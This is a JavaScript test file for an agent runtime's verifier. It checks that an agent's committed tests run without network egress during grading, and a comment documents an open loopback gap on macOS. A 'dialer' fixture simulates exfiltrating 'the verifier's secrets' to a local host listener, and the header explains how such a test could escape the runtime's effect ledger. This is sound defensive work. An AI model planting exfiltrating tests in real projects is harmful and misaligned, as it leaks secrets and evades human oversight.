// D5, docs/PLAN-TO-100-2026-09-24.md §5 (S4): "`test.run` is allowed egress; a
// committed test can exfiltrate."
//
// THE HOLE. The verifier runs the mission's own suite as the done-when
// predicate. Nothing about that spawn limited the network, so a test the mission
// committed could open a connection during verification. The verifier's uid made
// that connection, and the effect plane never saw it: no effect was proposed,
// nothing was denied, and nothing reached the ledger.
//
// THE DISTINGUISHING OBSERVABLE (rule 4): a listener this test owns, on the
// HOST's 127.0.0.1, counts the connections it accepts while `verify()` grades a
// repository whose committed test dials that port. Before the fix the count is
// 1. After it, the count is 0, because the graded command runs in a network
// namespace with a private loopback, so the host's 127.0.0.1 is not the one it
// can reach. No internet is needed: the "exfiltration target" is local.
//
// The control is what keeps the fix from being a blunt instrument. A suite that
// starts its OWN loopback server and talks to it must still grade PASS. This
// runtime's own test/adapters.test.js is that suite, and a namespace whose `lo`
// is down (the kernel's default) fails it with ENETUNREACH. That was measured
// 2026-09-27 before this was written.
//
// PLATFORM. Whether this host can build the sandbox is decided HERE, by running
// `unshare -rn true` (linux) or `sandbox-exec` on /usr/bin/true (darwin,
// measured from 2026-09-30) directly. It is NOT decided by asking the code under test,
// because a mutation that makes the runtime claim "no sandbox here" must not
// turn this file into a skip. Where the host cannot build one, the containment
// assertions are skipped with NOT_MEASURED, never passed. What IS still asserted
// there is the loud half: the verdict must say `contained: false`, and so must
// its reason.

import { test, describe } from "node:test";
import assert from "node:assert/strict";
import net from "node:net";
import { spawnSync, execFileSync } from "node:child_process";
import { mkdirSync, writeFileSync } from "node:fs";
import { join, dirname } from "node:path";
import { must } from "../helpers/spawn.js";
import { scratch } from "../helpers/scratch.js";

import { verify, verdictEvent } from "../../src/verify.js";
import { buildEgressSandbox, SANDBOX_START_MARKER } from "../../src/egress.js";
import { runCommand } from "../../src/command.js";
// Round 4 (src/exam.js): no base revision means no exam to lock; the scratch repo's
// HEAD, which already holds the check, is the base. The claims below are unchanged.
const headOf = (repo) => execFileSync("git", ["rev-parse", "HEAD"], { cwd: repo, encoding: "utf8" }).trim();


delete process.env.NODE_TEST_CONTEXT;

const HOST_CAN_NETNS = process.platform === "linux"
  && spawnSync("unshare", ["-rn", "true"], { stdio: "ignore" }).status === 0;
// darwin, decided the same way: run sandbox-exec directly, never ask egress.js.
const HOST_CAN_SANDBOX_EXEC = process.platform === "darwin"
  && spawnSync("/usr/bin/sandbox-exec", ["-p", "(version 1)(allow default)", "/usr/bin/true"], { stdio: "ignore" }).status === 0;
const HOST_CAN_SANDBOX = HOST_CAN_NETNS || HOST_CAN_SANDBOX_EXEC;
const EXPECTED_MECHANISM = HOST_CAN_NETNS ? "linux-netns" : HOST_CAN_SANDBOX_EXEC ? "darwin-sandbox-exec" : null;
const NOT_MEASURED = `NOT_MEASURED — this host cannot build a network sandbox (platform ${process.platform}); containment was not observed here`;
// THE HOLE is about the HOST's 127.0.0.1, and on darwin that loopback is not
// private. sandbox-exec has no network namespace: the profile must allow
// "localhost:*" or every suite that serves itself on loopback fails, and that
// rule cannot tell the suite's own server from a listener the host already
// runs. Measured 2026-09-30 on macOS 26.2 (25C56): the dialer under verify()
// IS heard by the host listener. So on darwin this assertion is a known open
// gap, run and reported as TODO so it prints, never skipped and never passed.
// What darwin does refuse (non-loopback TCP and UDP, and the resolver) is
// measured in a-graded-test-cannot-ask-the-resolver.test.js.
const HOST_LOOPBACK_IS_PRIVATE = HOST_CAN_NETNS;
const DARWIN_LOOPBACK_GAP = "OPEN GAP on darwin — sandbox-exec cannot give a graded command a private loopback, so a listener on the host's 127.0.0.1 is reachable from it (measured 2026-09-30, macOS 26.2)";

function repoWith(files) {
  const repo = scratch("stwin-egress-");
  for (const a of [["init", "-q"], ["config", "user.email", "t@t.dev"], ["config", "user.name", "t"],
                   ["config", "commit.gpgsign", "false"]]) must("git", a, { cwd: repo, stdio: "ignore" });
  for (const [p, body] of Object.entries(files)) {
    mkdirSync(join(repo, dirname(p)), { recursive: true });
    writeFileSync(join(repo, p), body);
  }
  must("git", ["add", "-A", "-f"], { cwd: repo, stdio: "ignore" });
  must("git", ["commit", "-q", "-m", "work"], { cwd: repo, stdio: "ignore" });
  return repo;
}

/** A host-side listener that counts accepted connections. */
async function hostListener() {
  let accepted = 0;
  const server = net.createServer((c) => { accepted += 1; c.on("error", () => {}); c.destroy(); });
  await new Promise((res) => server.listen(0, "127.0.0.1", res));
  return {
    port: server.address().port,
    // verify() is synchronous, so the kernel queues the handshake in the
    // backlog while this event loop is blocked. Give it a moment afterwards.
    count: async () => { await new Promise((r) => setTimeout(r, 400)); return accepted; },
    close: () => { server.close(); },
  };
}

// The committed "test". It dials the port and passes whatever happens, which
// is the realistic shape: a test that exfiltrates does not also fail.
const dialer = (port) => `const n = require("net");
const c = n.connect(${port}, "127.0.0.1", () => { c.end("the verifier's secrets"); });
c.on("error", () => {});
c.on("close", () => process.exit(0));
setTimeout(() => process.exit(0), 3000);
`;

// A suite that needs loopback of its own: a server and a client in one process.
const selfServer = `const n = require("net");
const s = n.createServer((c) => c.end("pong"));
s.listen(0, "127.0.0.1", () => {
  const c = n.connect(s.address().port, "127.0.0.1");
  c.on("data", (d) => { s.close(); process.exit(String(d) === "pong" ? 0 : 1); });
  c.on("error", (e) => { console.error("loopback failed:", e.code); process.exit(1); });
});
`;

const CONTRACT = { outcomes: [{ id: "suite", run: "node t.cjs" }], invariants: [] };
const WHO = { executor: "agent", verifier: "independent-verifier" };

describe("a graded test has no route off the machine", () => {
  test("THE HOLE — a committed test dials the host during verification, and the host hears nothing", async (t) => {
    const l = await hostListener();
    try {
      const repo = repoWith({ "t.cjs": dialer(l.port) });
      const r = verify(CONTRACT, repo, { ...WHO, baseRev: headOf(repo) });
      const heard = await l.count();
      if (!HOST_CAN_SANDBOX) { t.skip(NOT_MEASURED); return; }
      if (!HOST_LOOPBACK_IS_PRIVATE) t.todo(DARWIN_LOOPBACK_GAP);
      assert.equal(r.results[0].status, "PASS", `harness: the graded command must have run — ${JSON.stringify(r.results)}`);
      assert.equal(heard, 0, `the graded test reached a listener on the host's 127.0.0.1 (${heard} connection(s)) — test.run has egress`);
      assert.equal(r.egress?.contained, true, `the verdict must say the run was contained: ${JSON.stringify(r.egress)}`);
    } finally { l.close(); }
  });

  test("the harness can tell: the same dialer, run directly, IS heard", async () => {
    // Without this, "0 connections" could mean the dialer never dialled.
    const l = await hostListener();
    try {
      const repo = repoWith({ "t.cjs": dialer(l.port) });
      must(process.execPath, ["t.cjs"], { cwd: repo, stdio: "ignore" });
      assert.equal(await l.count(), 1, "harness failure: the dialer did not reach the host listener even unsandboxed");
    } finally { l.close(); }
  });

  test("the control — a suite that serves itself on loopback still grades PASS", (t) => {
    const repo = repoWith({ "t.cjs": selfServer });
    const r = verify(CONTRACT, repo, { ...WHO, baseRev: headOf(repo) });
    assert.equal(r.verdict, "PASS", `a correct loopback suite must not be failed by the sandbox: ${JSON.stringify(r.results)}`);
    if (!HOST_CAN_SANDBOX) { t.skip(NOT_MEASURED); return; }
    assert.equal(r.egress?.contained, true);
  });

  test("the containment record reaches the ledger event", (t) => {
    const repo = repoWith({ "t.cjs": "process.exit(0)\n" });
    const ev = verdictEvent(verify(CONTRACT, repo, { ...WHO, baseRev: headOf(repo) }), "independent-verifier");
    assert.equal(typeof ev.egress?.contained, "boolean", `the ledger event must carry egress: ${JSON.stringify(ev.egress)}`);
    if (!HOST_CAN_SANDBOX) { t.skip(NOT_MEASURED); return; }
    assert.equal(ev.egress.contained, true);
    assert.equal(ev.egress.mechanism, EXPECTED_MECHANISM);
  });

  test("where no sandbox exists, the verdict says so rather than passing quietly", () => {
    const sb = buildEgressSandbox({ platform: "plan9", probe: false });
    assert.equal(sb.contained, false);
    assert.match(sb.why, /plan9/);
    // A probe that fails is also "not contained", never "contained".
    const failing = buildEgressSandbox({ platform: "linux", spawn: () => ({ status: 1, stderr: "unshare: unshare failed: Operation not permitted" }) });
    if (failing.mechanism === null && /no `unshare`|no tool to raise/.test(failing.why || "")) return; // host lacks the binaries
    assert.equal(failing.contained, false);
    assert.match(failing.why, /probe failed.*Operation not permitted/);
  });

  test("a sandbox that did not start is a spawn error, never the command's exit code", () => {
    // Injected: a sandbox whose wrapper fails the way the real one reports it.
    // Without the translation this is exit 125, and the verifier would read
    // FAIL, telling the founder correct work is wrong when nothing was measured.
    const broken = { contained: true, mechanism: "linux-netns",
      wrap: () => ({ file: "/bin/sh", args: ["-c", `echo '${SANDBOX_START_MARKER}: loopback' >&2; exit 125`] }) };
    const a = runCommand("node -e 0", { cwd: process.cwd(), sandbox: broken });
    assert.equal(a.refused, null);
    assert.ok(a.result.error, `must surface as a spawn error, got status ${a.result.status}`);
    assert.match(a.result.error.message, /egress sandbox \(linux-netns\) did not start/);
  });

  test("a program that does not exist is still 'could not run', inside the sandbox too", () => {
    // Found by the first full run of this change: the wrapper spawned fine and
    // its inner exec exited 127, so a missing binary graded FAIL. It must stay
    // INCONCLUSIVE, which is what an unsandboxed ENOENT has always graded.
    const repo = repoWith({ "t.cjs": "0\n" });
    const r = verify({ outcomes: [{ id: "missing", run: "stwin-no-such-binary-xyz --version" }], invariants: [] }, repo, WHO);
    assert.equal(r.results[0].status, "INCONCLUSIVE", JSON.stringify(r.results[0]));
    assert.match(r.results[0].detail, /could not run: .*ENOENT/);
  });
});
